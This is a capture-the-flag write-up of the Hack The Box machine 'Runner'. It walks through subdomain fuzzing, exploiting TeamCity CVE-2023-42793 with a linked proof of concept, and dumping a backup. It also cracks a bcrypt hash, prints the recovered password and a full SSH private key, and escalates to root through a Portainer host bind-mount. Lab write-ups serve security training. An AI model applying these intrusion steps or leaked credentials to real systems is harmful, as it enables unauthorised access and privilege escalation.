---
name: Runner
difficulty: Medium
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/029d258b4444bc4226b90b1f8f27d086.png
active: false
---

# Enumeration

Website itself doesn't have anything too interesting. Gobuster shows `/assets` is a path.

Fuzzing for subdomains didn't return anything with my first couple of tries.

After not finding anything else I returned and tried some new lists and got a result:

```shell
$ ffuf -w /usr/share/seclists/Discovery/DNS/bug-bounty-program-subdomains-trickest-inventory.txt -u http://runner.htb -H "HOST: FUZZ.runner.htb" -fs 154
teamcity
```

# TeamCity

TeamCity is a CI/CD Tool made by JetBrains. It's running version `2023.05.3 (build 129390)`. It's weak to `CVE-2023-42793`

Here's a POC we can use: [https://github.com/H454NSec/CVE-2023-42793](https://github.com/H454NSec/CVE-2023-42793)

We now have a login for the panel:
```shell
$ python3 rce.py -u http://teamcity.runner.htb/   
[+] http://teamcity.runner.htb/login.html [<user>:<pass>]
```

After doing some looking around, I made some attempts to create my own build config with a terminal command for a reverse shell. I wasn't able to get it to build though as it needed an "agent" which I don't believe I can add.

While digging around I found a backup section under administration, once you create it there's a dump for the database.

We find these hashes under `users`.

```csv
ID, USERNAME, PASSWORD, NAME, EMAIL, LAST_LOGIN_TIMESTAMP, ALGORITHM
1, admin, $2a$07$neV5T/BlEDiMQUs.gM1p4uYl8xl8kvNUo4/8Aja2sAWHAQLWqufye, John, john@runner.htb, 1714991978354, BCRYPT
2, matthew, $2a$07$q.m8WQP8niXODv55lJVovOmxGtg6K/YPHbD48/JQsdGLulmeVo.Em, Matthew, matthew@runner.htb, 1709150421438, BCRYPT
11, h454nsec6458, $2a$07$rCKkd6RTVc.MpnOU.Ipk4eAYyBHh/5NKES5CCwtuE4vrb.ZmE.OJC, , "", 1714992251695, BCRYPT
```

Matthew is crackable:
```shell
$ hashcat -m 3200 -a 0 '$2a$07$q.m8WQP8niXODv55lJVovOmxGtg6K/YPHbD48/JQsdGLulmeVo.Em' /usr/share/wordlists/rockyou.txt.gz
matthew:piper123
```

Looking through the backup some more we can find a private key: `/config/projects/AllProjects/pluginData/ssh_keys/ida_rsa`

```key
-----BEGIN OPENSSH PRIVATE KEY-----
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
KgK8c9z2ecgZsAAAALam9obkBydW5uZXI=
-----END OPENSSH PRIVATE KEY-----
```

Set perms and generate the pub to find the username:
```shell
$ chmod 600 john
$ ssh-keygen -y -f john > john.pub
$ cat john.pub

ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCWTatGGbtPZ2DbPf5jqKhI5WzO82UDjBFLi3LyqsYxIKmdnIQhI+WG0calO7SgYjXUVO6fsfNCPs6t7tgwL5KwwiVLvwwZTaiBvROnZs5jlE3X9f0yIr9ITiWJOeOE9TUWoEh7GZcqWBL+O/ntZS1zkKyBNQZiSlpfpxPaB6I2ocucHlAP5kolYF+UXo/2tO3OQR1xZgq0OnQ+Fy7UVRV5Ak6lvXfD8vQYaLJrZGRmCsjBdHqXdgJf6YFEV+FEUcuZ3+WDL9HYZCkFZQMH2tRL6a0embhzfvzqDXUg9mj7vgjsGE6fUjPYTko7S1baN5/KVjYytiA6OOrl+PQXPd6iPiHG1nK5/QZHwKrUCSjAnIM/TZfMi9VkoIwOBU0AwfkHsI5NfwKNTNzS+4pXmItKL69HHq9hClC/jCWHUfiFSWBpVKKagCqLMk9SrICL2hSEdcZjvXHmAJRd5QtkkxwNgoFnbPN7Hf6I8FiL21OycIhJci9MNvfZ+abWpGYhHJc= john@runner
```

# User john

SSH using the private key:
```shell
$ ssh john@runner.htb -i john.key
```

Running linpeas we can find another subdomain:
```shell
╔══════════╣ Hostname, hosts and DNS                                                                                                                           
runner                                                                                                                                                         
127.0.0.1 localhost                                                                                                                                            
127.0.1.1 runner runner.htb teamcity.runner.htb portainer-administration.runner.htb 
```

It's running Portainer, a docker management tool.

# Portainer

Simple enough, login with matthew's credentials cracked earlier: [http://portainer-administration.runner.htb/#!/auth](http://portainer-administration.runner.htb/#!/auth)

```
Username: matthew
Password: piper123
```

It's a pretty fresh install of portainer, not really much at first glance. It's running version `Community Edition 2.19.4`.

Two ideas come to mind.

* If you could create a privledged container you could escalate outside of it.
* Mount the host's files to a container and look through shell.

# Root

Matthew doesn't have the permissions needed to create a priviledged container.

If we go to the volume tab we can add a custom driver, I spent a good hour just trying to understand how to use these options, it's not documented well at all and the error messages aren't detailed whatsoever.

Add these options:
* `Name:` device `Value:` /
* `Name:` type     `Value:` none
* `Name:` o          `Value:` bind

Now simply create a container using the ubuntu image already installed: `sha256:ca2b0f26964cf2e80ba3e084d5983dab293fdb87485dc6445f3f7bbfc89d7459`

Add `/mnt/host` as the created volume, and then open the shell you can get `root.txt`.

```shell
$ cat /mnt/host/root/root.txt
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
```
